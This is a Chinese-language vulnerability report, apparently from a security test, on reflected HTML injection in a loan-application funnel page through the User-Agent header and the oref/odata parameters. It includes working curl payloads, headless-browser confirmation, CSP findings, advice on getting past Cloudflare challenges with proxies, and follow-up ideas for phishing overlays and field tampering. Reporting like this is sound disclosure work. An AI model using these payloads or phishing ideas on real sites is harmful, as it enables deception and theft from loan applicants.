# 贷款漏斗首页 hidden input 单引号属性闭合 → 反射型 HTML 注入

## 0. 结论（定级口径）
- 成立：服务端把 **HTTP_USER_AGENT**、GET 参数 **oref** / **odata** 原样写入单引号包裹的 `value`，单引号可闭合属性 → 任意标签注入。
- 不成立：页面 CSP `script-src 'self' 'nonce-…'; script-src-attr 'none'`，内联脚本与 on* 处理器被阻，未证实任意 JS 执行。
- 影响面：HTML 注入 —— 伪造表单/UI 覆盖申请页、篡改隐藏域值引导用户提交、植入第三方像素/iframe；配合可投递链接（oref/odata）可做定向钓鱼页。medium。

## 1. 前置
- 目标为漏斗型单页（首页即含全部 hidden input，如 `/?i_sid=<SID>`）。
- 出口需经记录代理/干净 IP：直连出口会被 Cloudflare 挑战（`403`，`cf-mitigated: challenge`）。
- 无需 Cookie / 账号 / Referer。

## 2. 找 sink
```bash
curl -sS -D hdr.txt -o page.html 'https://<FUNNEL_HOST>/'
grep -o '<input type="hidden"[^>]*>' page.html | head -50
```
命中特征：`value='...'`（单引号）+ name 含 `ua` / `oref` / `odata`。
模板侧成因：`data.tpl` 把 `HTTP_USER_AGENT` 写入 `campaignData['ua']`，父模板遍历 `campaignData` 生成 hidden input 时不做实体转义。

## 3. 反射证明：四类特殊字符全原样
```bash
curl -sS -A "MzzUA1'x\"y<z>q" 'https://<FUNNEL_HOST>/' | grep -o 'name="ua"[^>]*'
```
响应（真实回显）：
```html
<input type="hidden" name="ua" value='MzzUA1\'x"y<z>q'>
```
→ `' " < >` 一个都没转义。

## 4. 属性闭合 + 标签注入
```bash
curl -sS -A "MzzUA1'><img src=x id=injUA1 alt=injected>" 'https://<FUNNEL_HOST>/' \
  | grep -o '<img[^>]*injUA1[^>]*>'
```
响应（真实回显）：`<input type="hidden" name="ua" value='MzzUA1'><img src=x id=injUA1 alt=injected>'>`
→ 标签已跳出 value 属性，服务端无过滤。

## 5. 真浏览器确认（必做，决定定级）
CDP（headless Chromium）：
```
Network.setUserAgentOverride { userAgent: "MzzUA1'><img src=x id=injUA1 alt=injected>" }
Page.navigate https://<FUNNEL_HOST>/
Runtime.evaluate document.querySelector('[id^=inj]').outerHTML
Runtime.evaluate window.__canary
```
结果：`injnode = "<img src=\"x\" id=\"injUA1\" alt=\"injected\">"`（DOM 中真实存在）
`window.__canary = null`（内联 handler 被 CSP 阻）。

响应头 CSP 实测：
```
content-security-policy: script-src 'self' 'nonce-…'; script-src-attr 'none'; …
```

## 6. 同 sink 的 GET 参数入口（可放进链接投递）
```bash
curl -sS "https://<FUNNEL_HOST>/?oref=Koref1'q&odata=%7B%22aid%22%3A%22Kodata2%27q%22%7D" \
  | grep -E 'name="(oref|odata)"'
```
响应：
```html
<input type="hidden" name="oref" value='Koref1'q'>
<input type="hidden" name="odata" value='{"aid":"Kodata2'q"'>
```

## 7. 阴性对照（排除误报）
- `Cookie: <SESSION_COOKIE>=CkSess11'q"w<x>` → 页面 0 命中。
- `?email=Kemail7'q&phhm=Kphhm8'q&fname=..&lname=..&hpostal=..` → 0 命中（模板只把这些字段名 append 进 `missingFieldsList`，不输出值）。
→ 只有 campaignData 三元组（ua/oref/odata）是 sink。

## 8. 失败原因清单
| 现象 | 原因 |
|---|---|
| 403 / cf-mitigated: challenge | 出口 IP 被 Cloudflare 挑战，需换代理/记录代理 |
| 页面里 grep 不到 name="ua" | 漏了 `?i_sid=<SID>`，落到了别的站点模板；或该站点未启用 UA 采集 |
| 注入标签没出现在响应里 | 用了双引号 UA（属性是单引号包裹） |
| 标签在 DOM 里但脚本不执行 | 预期结果：CSP `script-src-attr 'none'`，本条定级就是 HTML 注入 |

## 9. 后续利用方向
- 篡改/新增隐藏字段，引导用户提交非预期的站点配置类参数；
- 在申请页叠加伪造表单（HTML 注入可任意布置元素），做定向钓鱼；
- 若同时存在无 CSP 的同源面（模板源码直读、跳转端点反射脚本），可续接真正的 JS 执行链。
